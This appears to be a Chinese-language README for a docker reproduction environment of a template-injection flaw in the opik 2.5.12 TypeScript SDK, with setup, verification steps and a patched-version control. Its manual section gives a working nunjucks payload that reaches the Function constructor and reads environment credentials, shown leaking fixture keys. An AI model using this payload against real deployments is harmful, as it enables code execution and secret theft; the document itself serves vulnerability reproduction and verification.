# Opik TypeScript SDK 2.5.12 —— CVE-2026-163645 复现环境

最小复现镜像（`role=repro`）：Node.js 22 + 官方 npm 包 **opik 2.5.12**（未打补丁）与
**opik 2.5.13**（已修复对照，同镜像内），外加 `/app/server.cjs` 最小 HTTP 演示外壳。

- 漏洞：`opik@2.5.12` 的 `Prompt.format()` → `renderJinja2Template()`（nunjucks）把
  filter/test 表保存在普通对象里，模板里可以把继承自 `Object.prototype` 的成员
  （如 `__lookupGetter__`）当作已注册 filter 解析，进而拿到 `Function` 构造函数，
  在 SDK 进程内执行任意 JS，读取 `process.env` 里的环境变量/凭据（CWE-1336）。
- 修复：2.5.13（commit `1b6e36f2ed424844b4eb5c03d9b35928c5e2f768`）把 `filters`/`tests`
  改成 `Object.create(null)`。
- 复现报告：`REPORT-CVE-2026-163645.md`；PoC：`poc/cve-2026-163645.py`；
  抓包证据：`evidence/CVE-2026-163645.pcap`；扩展检索候选文档：
  `docs/CVE-2026-163645-nvd-candidates.md`（关键词 `opik`，`selected=0`，未扩张）。

镜像内 `/app/server.cjs` 是最小演示外壳（Opik TypeScript SDK 是库、没有独立服务）：
- `GET  /health` —— 返回两个引擎版本（`{"vuln":"2.5.12","fixed":"2.5.13"}`）与 pid
- `POST /prompts` —— body `{"engine":"vuln|fixed","name":"...","template":"..."}`
  （模拟「攻击者可创建/编辑一个 jinja2 prompt」）
- `POST /prompts/<name>/render` —— body `{"engine":"vuln|fixed","variables":{...}}`
  （应用侧用 `new Prompt({type:"jinja2"}).format(variables)` 渲染）

`engine` 默认 `vuln`（opik 2.5.12）；`fixed`（opik 2.5.13）仅用于对照。
渲染时不联网、不调用 Opik 后端（`synced:true` + 空 client stub）。

## 镜像与 tar

- 镜像：`opik-sdk:2.5.12`（digest
  `sha256:acc690002476a1b25265236e53aab950a63ddb2e1650df4d29533f62d7bd9f41`）
- 外部 tar：交付在交付目录之外的 `/home/wsl/chat/docker_tar/`（文件 `opik_sdk_2.5.12.tar`；
  `sha256` / 字节数以 `MANIFEST.json` 的 `tar_sha256` / `tar_bytes` 为准，不依赖 `.tar.sha256`
  伴生文件）
- 校验与导入：

```bash
sha256sum /home/wsl/chat/docker_tar/opik_sdk_2.5.12.tar   # 对比 MANIFEST.json 的 tar_sha256 / tar_bytes
docker load -i /home/wsl/chat/docker_tar/opik_sdk_2.5.12.tar
docker images | grep opik-sdk        # 应见 opik-sdk:2.5.12
```

## 镜像瘦身审计摘要

- profile：`repro-rebuild`（允许重建瘦身）
- before_bytes：454928126（朴素单阶段：`node:22-slim` + 两套 `npm install`，保留
  `*.d.ts`/`*.map`/README/LICENSE 与 `/root/.npm` 缓存）
- after_bytes：306780511（多阶段：deps 阶段裁剪 node_modules 的文档/类型/映射并清 npm 缓存，
  runtime 阶段只拷贝 node_modules 与 `server.cjs`，并删除 npm/corepack）
- methods：`multi-stage-build`、`prune-node-modules-docs-types-maps`、`drop-npm-cache`、
  `drop-package-managers`、`single-install-layer`
- 瘦身后已在最终镜像（同一 digest）上重跑 `verify-image.sh` 与 `repro-verify.sh`，
  `slimming.verified_digest` = 镜像 digest

## 启动

```bash
# 固定宿主端口（只绑 127.0.0.1）：
docker run -d --name opik-163645-env -p 127.0.0.1:32813:8080 opik-sdk:2.5.12
docker port opik-163645-env

# 或者用随机端口（-P 每次重新分配宿主端口，必须现查）：
docker run -itdP --name opik-163645 opik-sdk:2.5.12
docker port opik-163645 8080/tcp
```

- 容器内 `8080` = 演示服务；容器内用户 `1000:1000`（`node`）；已删除 npm/corepack，无安装步骤。
- 无默认账号/口令（服务本身没有认证）。环境变量（夹具假凭据，非真实密钥）：
  - `OPIK_FAKE_API_KEY=sk-opik-fixture-4f8a2c9e17d34b6a`
  - `OPENAI_API_KEY=sk-openai-fixture-9b1d7e35c0a4f826`
  启动时可用 `-e OPIK_FAKE_API_KEY=...` 覆盖。
- 无需任何特权：不使用 `--privileged` / `--cap-add` / `--device` / `--network host`。
- **`-P` 会把端口发布到宿主所有接口**：本镜像仅为漏洞复现用途，服务无认证且允许渲染任意 jinja2
  模板（可被利用执行 JS），**严禁暴露到公网或不可信网络**；本地复现请用
  `-p 127.0.0.1:<端口>:8080`。

## 一键验证

```bash
cd /home/wsl/chat/opik_typescript_sdk_2.5.12
KIT=/home/wsl/yixuan_skills/vul/kit
P=$(docker port opik-163645-env 8080/tcp | head -1 | sed 's/.*://')

# 0) 服务身份
curl -s --noproxy '*' http://127.0.0.1:$P/health
#    {"ok":true,"service":"opik-prompt-format-demo","engines":{"vuln":"2.5.12","fixed":"2.5.13"},"pid":1}

# 1) 直接跑 PoC（对照 + 触发，全部断言应 PASS）
python3 poc/cve-2026-163645.py --target http://127.0.0.1:$P

# 2) 严格验证 + 抓包（生成 nonce、校验 PCAP 含 nonce、回写 MANIFEST）
"$KIT/scripts/repro-verify.sh" poc/cve-2026-163645.py --target http://127.0.0.1:$P \
    --cve CVE-2026-163645 --capture-port "$P" --project . --update-manifest --force
#    末行应为 REPRO_VERIFY: PASS
```

手工看漏洞（不抓包）：

```bash
B=http://127.0.0.1:$P
# 对照：良性模板（已注册 filter）
curl -s --noproxy '*' -H 'Content-Type: application/json' \
  -d '{"engine":"vuln","name":"benign","template":"Hello {{ name | upper }}"}' $B/prompts
curl -s --noproxy '*' -H 'Content-Type: application/json' \
  -d '{"engine":"vuln","variables":{"name":"world"}}' $B/prompts/benign/render
# -> {"ok":true,...,"output":"Hello WORLD"}

# 触发：继承的原型成员当 filter -> Function -> 读环境变量
TPL='{% set g = '"'"'__proto__'"'"' | __lookupGetter__ %}{% set F = g.call(g).constructor %}{{ F('"'"'return process.env.OPIK_FAKE_API_KEY'"'"')() }}'
curl -s --noproxy '*' -H 'Content-Type: application/json' \
  -d "$(python3 -c 'import json,sys;print(json.dumps({"engine":"vuln","name":"exploit","template":sys.argv[1]}))' "$TPL")" $B/prompts
curl -s --noproxy '*' -H 'Content-Type: application/json' \
  -d '{"engine":"vuln","variables":{}}' $B/prompts/exploit/render
# -> {"ok":true,"engine":"vuln","opik":"2.5.12","name":"exploit","output":"sk-opik-fixture-4f8a2c9e17d34b6a"}

# 对照：同一模板走已修复的 2.5.13 引擎
curl -s --noproxy '*' -H 'Content-Type: application/json' \
  -d "$(python3 -c 'import json,sys;print(json.dumps({"engine":"fixed","name":"exploit","template":sys.argv[1]}))' "$TPL")" $B/prompts
curl -s --noproxy '*' -H 'Content-Type: application/json' \
  -d '{"engine":"fixed","variables":{}}' $B/prompts/exploit/render
# -> {"ok":false,...,"error":"... Error: filter not found: __lookupGetter__"}
```

## 已知现象

- 容器里同时装了 opik 2.5.12（`/app/vuln`，有漏洞）和 2.5.13（`/app/fixed`，对照）。
  两个引擎共用同一个 HTTP 服务，通过请求体里的 `engine` 字段选择（默认 `vuln`）。
- `POST /prompts/<name>/render` 对渲染失败也返回 HTTP 200，错误放在 JSON 的
  `ok:false` + `error` 字段里（所以判断要看 body，不能只看状态码）。
- 抓包注意：`dumpcap` 需要一点启动时间，且 PoC 退出后立刻 stop 可能丢掉最后几毫秒的流量；
  PoC 在开头等待 2.5s、结尾等待 2s（仅在收到 `REPRO_NONCE` 时），让 7 个请求都进 pcap。
- 镜像内 npm/corepack 已删除，`docker exec ... npm` 会报 not found，这是预期的。
- 容器内 `OPIK_FAKE_API_KEY` / `OPENAI_API_KEY` 是**实验夹具假凭据**，不是真实密钥。

## 边界（这个环境不展示什么）

- 只覆盖 **SDK 本地渲染路径**（`Prompt.format` → `renderJinja2Template`），不含真实 Opik
  服务器/平台的 prompt 存储、权限与鉴权链路。
- 把「创建/编辑 prompt」与「渲染 prompt」做成两个 HTTP 端点是对库场景的最小适配；真实环境
  中攻击者可能通过 Opik 平台修改 prompt，变量来自调用方应用。
- 只实测 `opik@2.5.12`（受影响）与 `opik@2.5.13`（已修复）；2.2.123–2.5.11 未逐个实测。
- 只测 `jinja2` 模板类型；`mustache`/`python` 分支不在本 CVE 范围。
- 不展示任何真实凭据、不出站；利用完全在进程内完成。

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-163645 | PASS | 82 | evidence/CVE-2026-163645.pcap | poc/cve-2026-163645.py | REPORT-CVE-2026-163645.md | opik 2.5.12 renderJinja2Template resolved inherited Object.prototype.__proto__ getter as a nunjucks filter ('__proto__'\|__lookupGetter__), derived Function via g.call(g).constructor and executed JS in the SDK process: response returned fake env credentials sk-opik-fixture-4f8a2c9e17d34b6a / sk-openai-fixture-9b1d7e35c0a4f826 and container identity uid=1000 user=node; controls: benign '{{ name \| upper }}' rendered 'Hello WORLD' without leak and the same exploit template on patched opik 2.5.13 failed with 'filter not found: __lookupGetter__' |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
